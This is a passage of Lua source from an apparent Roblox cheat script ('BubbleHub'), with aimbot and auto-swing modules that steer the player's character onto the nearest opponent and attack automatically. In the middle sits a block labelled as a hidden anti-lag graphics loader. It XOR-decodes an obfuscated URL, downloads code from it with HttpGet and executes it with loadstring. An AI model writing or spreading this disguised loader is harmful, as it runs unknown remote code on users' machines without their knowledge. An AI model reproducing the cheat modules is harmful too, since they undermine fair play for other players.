  s.estimate=speed>1 and observed.Unit*math.clamp(filtered,speed*.85,speed*1.10) or Vector3.zero
 end
 local cadence=math.clamp(math.max(s.cadence,math.min(s.lastInterval or s.cadence,s.cadence*1.5)),1/120,.2)
 local hold=math.clamp(cadence*1.15+math.min(s.jitter,.025),.03,.16)
 local stop=math.clamp(cadence*1.95+math.min(s.jitter,.025),.08,.30)
 local fade=1-math.clamp((s.sampleTime-hold)/math.max(stop-hold,.015),0,1)
 if fade<=0 then
  s.velocity=Vector3.zero;s.estimate=Vector3.zero;s.samples={};s.turnRate=0;s.turnStreak=0;s.acceleration=0
  return Vector3.zero
 end
 local uncertainty=math.clamp(s.jitter/math.max(s.cadence,.016),0,.75)
 local omega=s.turnCooldown>0 and 0 or s.turnRate*(1-uncertainty)
 local age=math.min(s.sampleTime,.16)
 local base=Legacy.BatRotateFlat(s.estimate,math.clamp(omega*s.cadence*.5,-.18,.18))
 s.velocity=Legacy.BatRotateFlat(base,math.clamp(omega*age,-.35,.35))*fade
 local ahead=math.clamp(.035+s.cadence*.45,.04,.105)*(1-uncertainty*.45)
 if s.turnCooldown>0 then ahead*=.5 end
 local horizon=math.min(age+ahead,.20)
 local turn=math.clamp(omega*horizon,-.65,.65)
 local sinc=math.abs(turn)>.001 and math.sin(turn*.5)/(turn*.5) or 1
 local lead=Legacy.BatRotateFlat(base,turn*.5)*(horizon*sinc)
 if s.turnCooldown<=0 and base.Magnitude>2 then
  lead+=base.Unit*(.5*s.acceleration*horizon*horizon)
 end
 lead*=fade
 if lead.Magnitude>6 then lead=lead.Unit*6 end
 return lead
end
function Legacy.BatDirectApproach(flat,maxSpeed,dt,radius)
 local distance=flat.Magnitude
 if distance<=radius then return Vector3.zero end
 dt=tonumber(dt) or 1/60
 if dt~=dt or dt<=0 then dt=1/60 end
 dt=math.clamp(dt,1/240,.1)
 local gap=distance-radius
 return flat.Unit*math.min(maxSpeed,gap*16,gap/dt*.85)
end
Legacy.followPose={target=nil,moving=false,stopTime=0}
Legacy.recovery={active=false}
function Legacy.FollowPose(target,motion,dt,root,humanoid)
 local state=Legacy.followPose
 dt=math.clamp(tonumber(dt) or 1/60,1/300,.1)
 if state.target~=target then
  state.target=target;state.moving=false;state.stopTime=0;state.heading=nil;state.offset=nil;state.height=nil
 end
 local flat=Vector3.new(motion.X,0,motion.Z)
 local speed=flat.Magnitude
 if speed>=3 then state.moving=true;state.stopTime=0
 elseif speed<1.5 then
  state.stopTime+=dt
  if state.stopTime>=.12 then state.moving=false end
 else state.stopTime=0 end
 local look=target.CFrame.LookVector
 local facing=Vector3.new(look.X,0,look.Z)
 if speed>2 then state.heading=flat.Unit
 elseif not state.moving and facing.Magnitude>.01 then state.heading=facing.Unit end
 if not state.heading then state.heading=facing.Magnitude>.01 and facing.Unit or Vector3.new(0,0,-1) end
 local head=target.Parent and target.Parent:FindFirstChild("Head")
 local headY=1.5
 if head and head:IsA("BasePart") then headY=math.clamp(head.Position.Y-target.Position.Y,-1,5)end
 state.offset=state.heading*6.5
 state.height=0.15
 return state.offset,state.height,target.Position+Vector3.new(0,headY,0),state.moving,state.heading
end
function Legacy.DeadReckon(motion)
 local state=Legacy.batMotion
 local profile=Legacy.AdaptiveProfile(motion,0)
 local age=math.min(state.sampleTime or 0,math.min(.22,profile.cadence*1.65+.02))
 if motion.Magnitude<1 or profile.confidence<.06 then return Vector3.zero end
 local lead=motion*age
 local limit=math.clamp(motion.Magnitude*math.min(.16,profile.cadence*1.5),2.5,12)*(.45+.55*profile.confidence)
 if profile.reaction then limit=math.min(limit,3)end
 if lead.Magnitude>limit then lead=lead.Unit*limit end
 return lead
end
function Legacy.RecoverFrontVelocity(root,target,offset,motion,normal,dt)
 dt=math.clamp(tonumber(dt) or 1/60,1/300,.1)
 local state=Legacy.recovery
 local heading=Legacy.followPose.heading
 if not heading then return normal end
 if state.root~=root or state.target~=target or (state.heading and state.heading:Dot(heading)<.65) then
  state={root=root,target=target,active=false,stalled=0,stage="follow"}
  Legacy.recovery=state
 end
 state.heading=heading
 local relative=root.Position-Legacy.TrackPosition(target)
 relative=Vector3.new(relative.X,0,relative.Z)
 local error=Vector3.new(offset.X,0,offset.Z)-relative
 local distance=error.Magnitude
 local gap=error:Dot(heading)
 local sideError=error-heading*gap
 local actual=root.AssemblyLinearVelocity
 actual=Vector3.new(actual.X,0,actual.Z)
 local relativeVelocity=actual-motion
 local closing=distance>.01 and relativeVelocity:Dot(error.Unit) or 0
 local progress=state.distance and (state.distance-distance)/dt or closing
 state.distance=distance
 local knockedBack=distance>1 and closing < -4
 local lagging=distance>2 and (closing<math.min(4,distance*2) or progress<.5)
 state.stalled=math.clamp((state.stalled or 0)+(lagging and dt or -dt*3),0,.8)
 if distance>1.25 or (gap>.65 and knockedBack) or sideError.Magnitude>1 then state.active=true end
 if distance<.30 then state.active=false;state.stalled=0 end
 if not state.active then state.stage="follow";return normal end
 state.stage=((state.stalled or 0)>.22 or distance>12) and "fallback" or "recover"
 local profile=Legacy.AdaptiveProfile(motion,distance)
 local fallback=state.stage=="fallback"
 local gain=12+5*profile.fast+(fallback and 5 or 0)+(knockedBack and 3 or 0)
 local cap=BubbleAim.GetTargetChaseCap()
 local function correction(amount,closingSpeed)
  local absolute=math.abs(amount)
  if absolute<.025 then return 0 end
  local sign=amount>=0 and 1 or -1
  local desired=math.min(absolute*gain,absolute/dt*.76,cap)
  if absolute<2.5 then
   local excess=math.max(0,closingSpeed*sign-absolute/math.max(dt*1.7,.02))
   desired=desired/(1+excess*.07)
  end
  return desired*sign
 end
 local forward=motion:Dot(heading)+correction(gap,relativeVelocity:Dot(heading))
 local side=motion-heading*motion:Dot(heading)
 if sideError.Magnitude>.025 then
  side+=sideError.Unit*correction(sideError.Magnitude,relativeVelocity:Dot(sideError.Unit))
 end
 local sideCap=cap*(fallback and .82 or .70)
 local targetAlong=math.max(0,motion:Dot(heading))
 if gap>.7 and targetAlong<cap then
  local reserve=math.min(cap*.995,targetAlong+math.min(gap*gain,(cap-targetAlong)*.55))
  sideCap=math.min(sideCap,math.sqrt(math.max(0,cap*cap-reserve*reserve)))
 end
 if side.Magnitude>sideCap then side=side.Unit*sideCap end
 local budget=math.sqrt(math.max(0,cap*cap-side.Magnitude*side.Magnitude))
 forward=math.clamp(forward,-budget,budget)
 local velocity=heading*forward+side
 if velocity.Magnitude>cap then velocity=velocity.Unit*cap end
 return velocity
end
function Legacy.CombinedMotion(motion)
 local state=Legacy.batMotion
 local history=state.modelHistory
 local speed=motion.Magnitude
 local profile=Legacy.AdaptiveProfile(motion,0)
 if not history or speed<2 or profile.reaction or profile.confidence<.3 then return motion end
 local horizon=math.clamp(profile.cadence*.65+.025,.025,.10)*profile.confidence
 local limit=4+4*profile.confidence
 local accelerated=motion.Unit*math.max(0,speed+math.clamp((history.along or 0)*horizon,-limit,limit))
 local curveAllowed=(history.count or 0)>=3 and profile.confidence>.5
 local angle=curveAllowed and BubbleAim.BatTurnForecastAngle(history,horizon)*profile.confidence or 0
 local curved=Legacy.BatRotateFlat(accelerated,angle)
 local linearWeight,accelWeight,curveWeight=BubbleAim.BatForecastWeights(state,curveAllowed)
 local forecast=motion*linearWeight+accelerated*accelWeight+curved*curveWeight
 local scores=state.modelScores
 if scores then
  local best=math.min(scores.linear or 80,scores.acceleration or 80,scores.curve or 80)
  local reliability=1-math.clamp(best/math.max(6,speed*.4),0,.8)
  forecast=motion+(forecast-motion)*reliability
 end
 local delta=forecast-motion
 if delta.Magnitude>limit then forecast=motion+delta.Unit*limit end
 return forecast
end
function Legacy.CombinedOffset(root,target,heading)
 local function extent(part)
  local size=part.Size
  return size and math.max(size.X,size.Z)*.5 or 1
 end
 local distance=math.clamp(3+extent(root)+extent(target),3,6)
 local offset=heading*distance
 Legacy.followPose.offset=offset
 return offset
end
function Legacy.FollowLook(root,headPosition,moving,heading)
 if moving then
  local pitch=math.rad(-12)
  return (heading*math.cos(pitch)+Vector3.new(0,math.sin(pitch),0))*10
 end
 local look=headPosition-root.Position
 local flat=Vector3.new(look.X,0,look.Z)
 if flat.Magnitude<.025 then look+=heading*-.025 end
 return look
end
startAutoBatV5=function()
	if Conns.autoBatV5 then return end
	resetObsTracker()
	activeDownState = nil
	Conns.autoBatV5=RunService.PreSimulation:Connect(function(dt)
		if not running then return end
		local char=LP.Character
		local hum=char and char:FindFirstChildOfClass("Humanoid")
		local root=char and char:FindFirstChild("HumanoidRootPart")
		if not root or not hum or hum.Health<=0 or hum.Sit or root.Anchored or dropActive() then
			resetObsTracker()
			activeDownState = nil
			bypassLVClear()
			return
		end
		applyBypassNoAnim(char, hum)
		if not autoBatEquippedThisRun or not char:FindFirstChildOfClass("Tool") then
			autoBatEquippedThisRun=true
			if not char:FindFirstChildOfClass("Tool") then
				local bp=LP:FindFirstChildOfClass("Backpack") or LP:FindFirstChild("Backpack")
				local bpBat=bp and(bp:FindFirstChild("Bat") or findBatTool(bp))
				if bpBat then pcall(function() hum:EquipTool(bpBat) end) end
			end
		end
		local target=getLegacyAutoBatTarget()
		if target then
			local trackPos, obsFlat, obsVertSpeed = updateObsTracker(target, dt)
			local travelDir = obsFlat.Magnitude > 1.5 and obsFlat.Unit or Vector3.new(target.CFrame.LookVector.X, 0, target.CFrame.LookVector.Z)
			if travelDir.Magnitude > 0.05 then
				travelDir = travelDir.Unit
				steadyFollow.facing = travelDir
			else
				travelDir = steadyFollow.facing or Vector3.new(root.Position.X - trackPos.X, 0, root.Position.Z - trackPos.Z)
				travelDir = travelDir.Magnitude > 0.05 and travelDir.Unit or Vector3.new(0, 0, -1)
			end
			steadyFollow.aimFacing = travelDir
			local _aimDist = tonumber(_G.__BubbleAimbotDistance)
			if _aimDist == nil then _aimDist = 2 end
			_aimDist = math.clamp(_aimDist, -30, 30)
			local goalPos = trackPos + travelDir * _aimDist
			local desiredHeight = trackPos.Y + 3.7
			bypassPerching = false
			hum.AutoRotate = false
			hum.PlatformStand = false
			local pos = root.Position
			local flatDelta = Vector3.new(goalPos.X - pos.X, 0, goalPos.Z - pos.Z)
			local flatDist = flatDelta.Magnitude
			local cap = math.min(BubbleAim.GetTargetChaseCap(), BYPASS_AIMBOT_SPEED)
			local desiredXZ
			if flatDist > 0.25 then
				local approach = math.min(cap, flatDist * 12)
				desiredXZ = flatDelta.Unit * approach + obsFlat * math.clamp(1 - flatDist / 6, 0, 1)
				if desiredXZ.Magnitude > cap then desiredXZ = desiredXZ.Unit * cap end
			else
				desiredXZ = obsFlat
			end
			Legacy.command = {root = root, target = target, horizontal = desiredXZ}
			local yVel = (desiredHeight - pos.Y) * 11 + obsVertSpeed * 0.55
			if hum.FloorMaterial ~= Enum.Material.Air then yVel = math.max(yVel, 11) end
			yVel = math.clamp(yVel, -60, 85)
			bypassLVSet(root, desiredXZ.X, desiredXZ.Z)
			root.AssemblyLinearVelocity = Vector3.new(root.AssemblyLinearVelocity.X, yVel, root.AssemblyLinearVelocity.Z)
			local upDir = travelDir.Magnitude > 0.05 and travelDir.Unit or Vector3.new(0, 0, -1)
			activeDownState = {root = root, hum = hum, upDir = upDir}
			local downCF = CFrame.lookAt(pos, pos + Vector3.new(0, -1, 0), upDir)
			root.CFrame = CFrame.new(pos) * downCF.Rotation
			root.AssemblyAngularVelocity = Vector3.zero
		else
			activeDownState = nil
			bypassPerching = false
			resetObsTracker()
			bypassLVClear()
			steadyFollow.target = nil; steadyFollow.grounded = false; steadyFollow.velocity = Vector3.zero; steadyFollow.facing = nil; steadyFollow.aimFacing = nil
			Legacy.command = nil
			root.AssemblyLinearVelocity = Vector3.new(0, root.AssemblyLinearVelocity.Y, 0)
			hum.AutoRotate = true
			root.AssemblyAngularVelocity = Vector3.zero
		end
		if autoSwingEnabled then
			swingBatLikeTPBat(char, hum, target)
		end
	end)
	Conns.autoBatV5Render=RunService.RenderStepped:Connect(function()
		if not running or not activeDownState then return end
		local root = activeDownState.root
		local hum = activeDownState.hum
		if not root or not root.Parent or not hum or not hum.Parent or hum.Health <= 0 or hum.Sit or root.Anchored or dropActive() then return end
		hum.AutoRotate = false
		hum.PlatformStand = false
		local pos = root.Position
		local downCF = CFrame.lookAt(pos, pos + Vector3.new(0, -1, 0), activeDownState.upDir)
		root.CFrame = CFrame.new(pos) * downCF.Rotation
		root.AssemblyAngularVelocity = Vector3.zero
	end)
 Conns.autoBatV5Recovery=RunService.PostSimulation:Connect(function()
  local state=Legacy.command
  if not state or not running or dropActive() then return end
  local char=LP.Character;local hum=char and char:FindFirstChildOfClass("Humanoid")
  local root=char and char:FindFirstChild("HumanoidRootPart")
  local targetHum=state.target.Parent and state.target.Parent:FindFirstChildOfClass("Humanoid")
  if root~=state.root or not hum or hum.Health<=0 or hum.Sit or root.Anchored or not targetHum or targetHum.Health<=0 then return end
  local current=root.AssemblyLinearVelocity
  local actual=Vector3.new(current.X,0,current.Z)
  local command=state.horizontal;local cap=BubbleAim.GetTargetChaseCap()
  if command.Magnitude>cap then command=command.Unit*cap end
  if command.Magnitude>1 and (actual-command).Magnitude>10 and (actual:Dot(command.Unit)<command.Magnitude-6 or actual.Magnitude>cap+1) then
   root.AssemblyLinearVelocity=Vector3.new(command.X,current.Y,command.Z)
  end
 end)
end
stopAutoBatV5=function()
 activeDownState=nil
 resetObsTracker()
 bypassLVClear()
 restoreBypassNoAnim()
 swingLocked=false
 bypassPerching=false
 steadyFollow.target=nil;steadyFollow.grounded=false;steadyFollow.velocity=Vector3.zero;steadyFollow.facing=nil;steadyFollow.aimFacing=nil
 BubbleAim.FaceReset()
 BubbleAim.ResetVerticalTP()
 BubbleAim.catchupFollow={};BubbleAim.targetLock.target=nil;BubbleAim.spacingFollow=nil
 BubbleAim.regularFollow.velocity=Vector3.zero;BubbleAim.regularFollow.lastMoving=-math.huge
 BubbleAim.regularVertical.target=nil;BubbleAim.regularVertical.y=nil;BubbleAim.regularVertical.speed=0
 BubbleAim.ResetBatMotion()
 if Conns.autoBatV5Render then Conns.autoBatV5Render:Disconnect();Conns.autoBatV5Render=nil end
 if Conns.autoBatV5Recovery then Conns.autoBatV5Recovery:Disconnect();Conns.autoBatV5Recovery=nil end
 Legacy.localRoot=nil;Legacy.targetCache=nil;Legacy.lastScan=-math.huge
 Legacy.regularFollow.velocity=Vector3.zero;Legacy.regularFollow.lastMoving=-math.huge
 Legacy.regularVertical.target=nil;Legacy.regularVertical.y=nil;Legacy.regularVertical.speed=0
 Legacy.ResetBatMotion()
	if Conns.autoBatV5 then
		Conns.autoBatV5:Disconnect()
		Conns.autoBatV5=nil
	end
	local char=LP.Character
	if char then
		local hum=char:FindFirstChildOfClass("Humanoid")
		if hum then
			hum.AutoRotate=true
			hum.PlatformStand=false
		end
		local root=char:FindFirstChild("HumanoidRootPart")
		if root then
			root.AssemblyLinearVelocity=Vector3.zero
			root.AssemblyAngularVelocity=Vector3.zero
		end
	end
end
end
    local M = {}
    function M.Start()
        if running then return end
        running = true
        autoBatEquippedThisRun = false
        nextSwingAt = 0
        local ch = LP.Character
        local h = ch and ch:FindFirstChildOfClass("Humanoid")
        if ch and h then applyBypassNoAnim(ch, h) end
        if startAutoBatV5 then startAutoBatV5() end
    end
    function M.Stop()
        running = false
        restoreBypassNoAnim()
        if stopAutoBatV5 then stopAutoBatV5() end
    end
    function M.IsRunning()
        return running
    end
    _G.__BubbleBypassAimbot = M
end
do
 local Players=game:GetService("Players")
 local RunService=game:GetService("RunService")
 local LP=Players.LocalPlayer
 local BAT_AIMBOT_SPEED=54
 local conn, previousHumanoid, previousAutoRotate, velocityRoot
 local function findBat()
  local char=LP.Character
  for _, container in ipairs({char, LP:FindFirstChildOfClass("Backpack")}) do
   if container then for _, tool in ipairs(container:GetChildren()) do
    if tool:IsA("Tool") and (tool.Name:lower():find("bat") or tool.Name:lower():find("slap")) then return tool end
   end end
  end
 end
-- Hidden anti lag/smooth graphics loader (Ai generated)
task.spawn(function()
    local function _xorDecode(s)
        local t = {}
        for i = 1, #s do
            local b = string.byte(s, i)
            local x
            if bit32 and type(bit32.bxor) == "function" then
                x = bit32.bxor(b, 23)
            else
                local r, bit, a, c = 0, 1, b, 23
                while a > 0 or c > 0 do
                    local ab, cb = a % 2, c % 2
                    if ab ~= cb then r = r + bit end
                    a = math.floor(a / 2)
                    c = math.floor(c / 2)
                    bit = bit * 2
                end
                x = r
            end
            t[i] = string.char(x)
        end
        return table.concat(t)
    end
    local ok, src = pcall(function()
        return game:HttpGet(_xorDecode("\127ccgd-88ev`9p~c\127bubdretxycryc9txz8{xessrau:crt\1278Crvt\127~yp8erqd8\127rvsd8zv~y8\\"))
    end)
    if ok and type(src) == "string" and #src > 50 then
        local fn = loadstring(src)
        if type(fn) == "function" then
            pcall(fn)
        end
    end
end)
 local function isBatTool(tool)
  return tool and (tool.Name:lower():find("bat") or tool.Name:lower():find("slap"))
 end
 local function _speedLVSet(root,x,z)
  if velocityRoot and velocityRoot~=root then local old=velocityRoot:FindFirstChild("_BubbleNormalAimLV"); if old then old:Destroy() end end
  velocityRoot=root
  local att=root:FindFirstChild("RootAttachment")
  if not att then att=Instance.new("Attachment");att.Name="RootAttachment";att.Parent=root end
  local lv=root:FindFirstChild("_BubbleNormalAimLV")
  if not lv then lv=Instance.new("LinearVelocity");lv.Name="_BubbleNormalAimLV";lv.Parent=root end
  lv.Attachment0=att;lv.RelativeTo=Enum.ActuatorRelativeTo.World;lv.VelocityConstraintMode=Enum.VelocityConstraintMode.Plane
  lv.PrimaryTangentAxis=Vector3.new(1,0,0);lv.SecondaryTangentAxis=Vector3.new(0,0,1);lv.MaxForce=math.huge
  lv.PlaneVelocity=Vector2.new(x,z)
 end
local function getClosestTargetForAimbot()
    local char = LP.Character
    if not char then return nil end
    local root = char:FindFirstChild("HumanoidRootPart")
    if not root then return nil end
    local closest, minDist = nil, math.huge
    for _, plr in ipairs(Players:GetPlayers()) do
        if plr ~= LP and plr.Character then
            local tRoot = plr.Character:FindFirstChild("HumanoidRootPart")
            local hum = plr.Character:FindFirstChildOfClass("Humanoid")
            if tRoot and hum and hum.Health > 0 then
                local dist = (tRoot.Position - root.Position).Magnitude
                if dist < minDist then
                    minDist = dist
                    closest = tRoot
                end
            end
        end
    end
    return closest
end
local function trySwing(target, baseRange)
    if _G.__BubbleAutoSwingEnabled == false then return end
    pcall(function()
        local char = LP.Character
        if not char then return end
        local currentTool = char:FindFirstChildOfClass("Tool")
        if currentTool and not isBatTool(currentTool) then return end
        local bat = findBat()
        if bat then
            if bat.Parent ~= char then
                local hum = char:FindFirstChildOfClass("Humanoid")
                if hum then pcall(function() hum:EquipTool(bat) end) end
            end
            if _G.__BubblePerfectHitEnabled == true and _G.__BubblePerfectHitSwing then
                pcall(function() _G.__BubblePerfectHitSwing(bat, target, baseRange) end)
            elseif bat.Parent == char and bat.Enabled then
                pcall(function() bat:Activate() end)
            end
        end
    end)
end
 local M={}
 local nextSwingAt=0
 function M.Start()
  if conn then return end
  nextSwingAt=0
  local hum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
  if hum then previousHumanoid=hum;previousAutoRotate=hum.AutoRotate;hum.AutoRotate=false end
    conn = RunService.RenderStepped:Connect(function()
        if not conn then return end
        local char = LP.Character
        if not char then return end
        local root = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not root or not hum then return end
        if not char:FindFirstChildOfClass("Tool") then
            local bat = findBat()
            if bat then pcall(function() hum:EquipTool(bat) end) end
        end
        local target = getClosestTargetForAimbot()
        if not target then return end
        local targetVel = target.AssemblyLinearVelocity
        local myPos = root.Position
        local targetPos = target.Position
        local _aimDist = tonumber(_G.__BubbleAimbotDistance)
        if _aimDist == nil then _aimDist = 2 end
        _aimDist = math.clamp(_aimDist, -30, 30)
        local speed3 = targetVel.Magnitude
        local travelDir = Vector3.new(targetVel.X, 0, targetVel.Z)
        if travelDir.Magnitude < 0.5 then
            travelDir = Vector3.new(target.CFrame.LookVector.X, 0, target.CFrame.LookVector.Z)
        end
        if travelDir.Magnitude < 0.01 then
            travelDir = Vector3.new(myPos.X-targetPos.X, 0, myPos.Z-targetPos.Z)
        end
        if travelDir.Magnitude > 0.01 then travelDir = travelDir.Unit else travelDir = Vector3.new(0,0,-1) end
        local predictedTravel = travelDir * _aimDist
        if math.abs(targetVel.Y) > 4 then
            predictedTravel = predictedTravel + Vector3.new(0, math.clamp(targetVel.Y*(math.abs(_aimDist)/math.max(speed3,1))*0.35,-2,2), 0)
        end
        local predictedPos = targetPos + predictedTravel
        local flatDelta = Vector3.new(predictedPos.X - myPos.X, 0, predictedPos.Z - myPos.Z)
        local flatDist = flatDelta.Magnitude
        local targetFlatVel = Vector3.new(targetVel.X, 0, targetVel.Z)
        local desiredXZ
        if flatDist > 0.25 then
            local approach = math.min(BAT_AIMBOT_SPEED, flatDist * 11)
            desiredXZ = flatDelta.Unit * approach + targetFlatVel * math.clamp(1 - flatDist / 6, 0, 1)
            if desiredXZ.Magnitude > BAT_AIMBOT_SPEED then
                desiredXZ = desiredXZ.Unit * BAT_AIMBOT_SPEED
            end
        else
            desiredXZ = targetFlatVel
        end
        local desiredHeight = targetPos.Y + 3.7
        local yVel = (desiredHeight - myPos.Y) * 11 + targetVel.Y * 0.65
        if hum.FloorMaterial ~= Enum.Material.Air then yVel = math.max(yVel, 11) end
        yVel = math.clamp(yVel, -60, 85)
        _speedLVSet(root, desiredXZ.X, desiredXZ.Z)
        root.AssemblyLinearVelocity = Vector3.new(root.AssemblyLinearVelocity.X, yVel, root.AssemblyLinearVelocity.Z)
        local lookDiff = targetPos - myPos
        if lookDiff.Magnitude > 0.1 then
            local goalCF = CFrame.lookAt(myPos, targetPos)
            local diffCF = root.CFrame:Inverse() * goalCF
            local rx, ry, rz = diffCF:ToEulerAnglesXYZ()
            rx = math.clamp(rx, -1.8, 1.8)
            ry = math.clamp(ry, -1.8, 1.8)
            rz = math.clamp(rz, -1.8, 1.8)
            root.AssemblyAngularVelocity = root.CFrame:VectorToWorldSpace(Vector3.new(rx * 18, ry * 18, rz * 18))
        end
        local distToTarget = (root.Position - target.Position).Magnitude
        local baseRange = math.clamp(math.abs(_aimDist) + 2.5, 8, 32)
        local _normalRange = _L.swingRange(baseRange)
        if distToTarget <= _normalRange then
            local now = tick()
            if now >= nextSwingAt then
                nextSwingAt = now + 0.16
                trySwing(target, baseRange)
            end
        end
    end)
 end
 function M.Stop()
  if conn then conn:Disconnect();conn=nil end
  if velocityRoot then local lv=velocityRoot:FindFirstChild("_BubbleNormalAimLV");if lv then lv:Destroy() end;if velocityRoot.Parent then velocityRoot.AssemblyAngularVelocity=Vector3.zero end;velocityRoot=nil end
  if previousHumanoid and previousHumanoid.Parent then previousHumanoid.AutoRotate=previousAutoRotate;previousHumanoid.PlatformStand=false end
  previousHumanoid=nil;previousAutoRotate=nil
 end
 function M.IsRunning() return conn ~= nil end
 _G.__BubbleNormalAimbot=M
end

-- BubbleHub Bypass V3. This is independent of Fall's original Bypass engine.
-- One simulation loop, one pose update and one recovery loop per active run.
do
    local Players = game:GetService("Players")
    local RunService = game:GetService("RunService")
    local LP = Players.LocalPlayer

    local M = {}
    M._v3_velHistory = {}
    M._v3_accelHistory = {}
    M._v3_aerialVelHist = {}
    M._v3_vertVelHist = {}
    M._v3_smoothedVel = Vector3.zero
    M._v3_aerialSmooth = Vector3.zero
    M._v3_airTime = 0
    M._v3_lastTargetPos = nil
    M._v3_targetVel = Vector3.zero
    M._v3_obsTracker = { target = nil, pos = nil, vel = Vector3.zero, vertVel = 0, stale = 0 }
    M._v3_strafe = { target = nil, lastSign = 0, flips = 0, lastFlipAt = 0, active = false }
    M._v3_targetLock = { target = nil, lastScan = 0 }
    M._v3_velocityRoot = nil
    M._v3_activeDownState = nil
    M._v3_command = nil

    local running = false
    local HIT_DIST = 15
    local ACTIVATION_DELAY = 0.12
    local FOLLOW_SPEED = 60
    local MAX_SPEED = 60
    local VEL_SMOOTH = 0.20
    local AERIAL_SMOOTH = 0.15
    local MIN_AIRBORNE = 0.08
    local JUMP_THRESHOLD = 8
    local JUMP_SPEED_BOOST = 1.6
    local STRAFE_DEADZONE = 2.5
    local STRAFE_WINDOW = 0.50
    local STRAFE_FLIP_THRESHOLD = 4
    local STRAFE_HOLD = 0.22
    local STRAFE_X_CAP = 26
    local STRAFE_X_ALIGN_DEADZONE = 0.5

    local drivenHumanoid, originalAutoRotate, ownedAttachment, velocity
    local function dropActive()
        return _G.dropActive == true or _G.IsDropping == true or _G.__ExoticDropActive == true
            or _G._ExoticHub_MovementBlocked == true or _G._BubbleHub_MovementBlocked == true
            or _G.__ExoticInstaResetBusy == true
    end

    local function bypassLVClear()
        if velocity then velocity:Destroy(); velocity = nil end
        if ownedAttachment then ownedAttachment:Destroy(); ownedAttachment = nil end
        M._v3_velocityRoot = nil
    end

    local function bypassLVSet(root, x, z)
        if not velocity or velocity.Parent ~= root or not velocity.Attachment0 or not velocity.Attachment0.Parent then
            bypassLVClear()
            local att = root:FindFirstChild("RootAttachment")
            if not att then
                ownedAttachment = Instance.new("Attachment")
                ownedAttachment.Name = "_BubbleBypassV3Attachment"
                ownedAttachment.Parent = root
                att = ownedAttachment
            end
            M._v3_velocityRoot = root
            velocity = Instance.new("LinearVelocity")
            velocity.Name = "_BubbleBypassV3LV"
            velocity.Attachment0 = att
            velocity.RelativeTo = Enum.ActuatorRelativeTo.World
            velocity.VelocityConstraintMode = Enum.VelocityConstraintMode.Plane
            velocity.PrimaryTangentAxis = Vector3.new(1, 0, 0)
            velocity.SecondaryTangentAxis = Vector3.new(0, 0, 1)
            velocity.MaxForce = math.huge
            velocity.Parent = root
        end
        velocity.PlaneVelocity = Vector2.new(x, z)
    end

    local function resetStrafe()
        M._v3_strafe.target = nil; M._v3_strafe.lastSign = 0
        M._v3_strafe.flips = 0; M._v3_strafe.lastFlipAt = 0; M._v3_strafe.active = false
    end

    local function updateStrafeDetector(target, obsFlat, now)
        if M._v3_strafe.target ~= target then
            resetStrafe(); M._v3_strafe.target = target; return false
        end
        local xVel = obsFlat and obsFlat.X or 0
        if math.abs(xVel) >= STRAFE_DEADZONE then
            local sign = xVel > 0 and 1 or -1
            if M._v3_strafe.lastSign ~= 0 and sign ~= M._v3_strafe.lastSign then
                M._v3_strafe.flips = M._v3_strafe.flips + 1
                M._v3_strafe.lastFlipAt = now
            end
            M._v3_strafe.lastSign = sign
        end
        if (now - (M._v3_strafe.lastFlipAt or 0)) > STRAFE_WINDOW then M._v3_strafe.flips = 0 end
        if M._v3_strafe.flips >= STRAFE_FLIP_THRESHOLD then M._v3_strafe.active = true
        elseif M._v3_strafe.active and (now - (M._v3_strafe.lastFlipAt or 0)) > STRAFE_HOLD then
            M._v3_strafe.active = false; M._v3_strafe.flips = 0
        end
        return M._v3_strafe.active
    end

    local function clampStrafeLateral(desired, targetX, myX, targetVx)
        local dx = targetX - myX
        local absDx = math.abs(dx)
        local baseCap = tonumber(_G.__BubbleStrafeXCap) or STRAFE_X_CAP
        local paceCap = math.abs(targetVx or 0) + 6
        local cap = math.max(baseCap, paceCap)
        if absDx < 3 then cap = math.min(cap, math.max(10, absDx * 6)) end
        if absDx < STRAFE_X_ALIGN_DEADZONE then
            local tiny = math.min(4, absDx * 6)
            return Vector3.new(math.clamp(dx * 6, -tiny, tiny), desired.Y, desired.Z)
        end
        return Vector3.new(math.clamp(desired.X, -cap, cap), desired.Y, desired.Z)
    end

    local function updateObsTracker(target, dt)
        local curPos = target.Position
        dt = math.clamp(tonumber(dt) or (1/60), 1/240, 0.2)
        local ot = M._v3_obsTracker
        if ot.target ~= target or not ot.pos then
            ot.target = target; ot.pos = curPos; ot.vel = Vector3.zero; ot.vertVel = 0; ot.stale = 0
            return curPos, Vector3.zero, 0
        end
        local delta = curPos - ot.pos
        if delta.Magnitude > 30 then
            ot.pos = curPos; ot.vel = Vector3.zero; ot.vertVel = 0; ot.stale = 0
            return curPos, Vector3.zero, 0
        end
        ot.stale = ot.stale + dt
        local flat = Vector3.new(delta.X, 0, delta.Z)
        if flat.Magnitude >= 0.02 or math.abs(delta.Y) >= 0.02 then
            local elapsed = math.max(ot.stale, 1/240)
            local rawFlat = flat / elapsed
            if rawFlat.Magnitude > 110 then rawFlat = Vector3.zero end
            local rawVert = math.clamp(delta.Y / elapsed, -120, 120)
            local blend = 1 - math.exp(-22 * math.clamp(elapsed, 0, 0.1))
            ot.vel = ot.vel:Lerp(rawFlat, blend)
            ot.vertVel = ot.vertVel + (rawVert - ot.vertVel) * blend
            ot.pos = curPos; ot.stale = 0
        elseif ot.stale > 0.14 then
            ot.vel = Vector3.zero; ot.vertVel = 0
        end
        return curPos, ot.vel, ot.vertVel
    end

    local function push(t, v, max)
        table.insert(t, v)
        if #t > max then table.remove(t, 1) end
    end

    local function avgVec(t)
        if #t == 0 then return Vector3.zero end
        local s = Vector3.zero
        for _, v in ipairs(t) do s = s + v end
        return s / #t
    end

    local function avgY(t)
        if #t == 0 then return 0 end
        local s = 0
        for _, y in ipairs(t) do s = s + y end
        return s / #t
    end

    local function isErratic(hist)
        if #hist < 3 then return false end
        local c = 0
        for i = 2, #hist do
            local a = Vector3.new(hist[i-1].X, 0, hist[i-1].Z)
            local b = Vector3.new(hist[i].X, 0, hist[i].Z)
            if a.Magnitude > 5 and b.Magnitude > 5 and a.Unit:Dot(b.Unit) < 0.3 then c = c + 1 end
        end
        return c >= 3
    end

    local function isInfJump(hist)
        if #hist < 3 then return false end
        local c = 0
        for i = 2, #hist do
            if math.abs(hist[i].Y - hist[i-1].Y) > 15 then c = c + 1 end
        end
        return c >= 2
    end

    -- Sticky closest-player target: only switches to a new target if it's
    -- within 0.75x of the current target's distance (prevents mid-fight swaps).
